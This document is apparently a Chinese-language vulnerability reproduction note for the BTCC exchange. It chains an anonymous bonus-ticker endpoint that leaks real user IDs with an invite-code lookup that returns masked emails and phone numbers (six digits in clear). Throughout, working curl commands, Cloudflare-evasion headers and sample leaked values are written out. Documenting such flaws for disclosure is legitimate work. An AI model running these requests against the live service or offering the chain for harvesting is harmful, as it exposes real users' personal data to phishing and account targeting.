## BTCC 邀请面匿名 PII 链（uid -> 邀请码 U+uid -> 脱敏邮箱/手机）

# ---- 前置 ----
# 零账号 / 零 Cookie / 零 token
# 浏览器类 UA + Referer 必需（裸 GET 可能被 Cloudflare 挑战，返回 403 HTML 而非 JSON）
# 本机有系统代理时必须 --noproxy '*'（python 用 requests(trust_env=False)），否则拿到代理页/被改写回包 = 假结论
# 只读，串行 >=1.5s

H='https://www.btcc.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

## 1) 匿名拉奖金滚动榜（拿真实 uid）
curl -sS --noproxy '*' --http1.1 -A "$UA" \
  -H 'Accept: application/json' \
  -H "Referer: $H/" \
  "$H/v2/inviteActivity/getShufflingBonusList"
# 200 判据：
# {"code":"OK","data":[{"uid":"fx77l8","bonusType":"GIVE","cashinBonus":10.0,
#   "createDate":"2026-11-18T01:17:59.879+0000"}, ...]}
# 实测恰好 20 条（固定最近 20 条）；pageNo / pageSize / limit / size / startTime 全部被忽略，
# 所以「翻页拿更多」走不通 —— 只能按时间反复采样滚动窗口累积 uid 池。

## 2) uid -> 邀请码 -> 脱敏邮箱
# 规则：个人邀请码 = "U" + uid
curl -sS --noproxy '*' --http1.1 -A "$UA" \
  -H 'Content-Type: application/json' -H "Referer: $H/" \
  -X POST "$H/v2/recommend/getEmailByInviteCode" \
  -d '{"inviteCode":"Ufi5v4b"}'
# 200 {"code":"OK","data":{"email":"r*************a@gmail.com"}}
# 形状：首字符 + 若干 * + 尾字符 + @ + 完整域名（域名与本地部分长度都泄露）

## 3) 手机注册用户 -> 脱敏手机号
curl -sS --noproxy '*' --http1.1 -A "$UA" \
  -H 'Content-Type: application/json' -H "Referer: $H/" \
  -X POST "$H/v2/recommend/getEmailByInviteCode" \
  -d '{"inviteCode":"Ufigfvp"}'
# 200 {"code":"OK","data":{"phone":"919397****"}}
# 形状：前 6 位明文 + 4 个 *  —— 比邮箱更接近可复原

## 4) 阴性对照（必做，排除固定回显 / 缓存）
curl -sS --noproxy '*' --http1.1 -A "$UA" \
  -H 'Content-Type: application/json' -H "Referer: $H/" \
  -X POST "$H/v2/recommend/getEmailByInviteCode" \
  -d '{"inviteCode":"Zfi5v4b"}'
# 200 {"code":"OK","data":{}}  <- 空对象 = 该码不存在，说明上一步是真查询结果

## 5) 边界确认：邀请写面强制 token（别再耗轮次）
curl -sS --noproxy '*' --http1.1 -A "$UA" \
  -H 'Content-Type: application/json' -H "Referer: $H/" \
  -X POST "$H/v2/inviteActivity/wakeUpInvitees" \
  -d '{"inviteeCustomerNumbers":"fi5v4b,f98qm7"}'
# 200 {"code":"10005","msg":"登入已過期"}
# 同族无 token 同样 10005：pnlInviteLink/current/set、queryInviteFriendInfo、
# getInvitationList、getInvitationStatistics —— 绑定/领取侧无会话重放不成立。

## 判据小结
# 成立 = (1) 匿名 200 且恰好 20 条真实 uid 流水 + (2) U+uid 返回非空脱敏 email/phone
#        + (3) 错误前缀返回 {}（阴性对照）
# 常见假阴性：
#  - 走了本机代理 / 平台 mitm -> 回代理页、被改写，或 TLS EOF
#  - 没带 UA/Referer -> Cloudflare managed challenge 403 HTML
#  - 用 uid 直接当 inviteCode（漏掉前缀 U） -> data:{}
#  - 以为 pageNo 能翻页 -> 参数被忽略，只有 20 条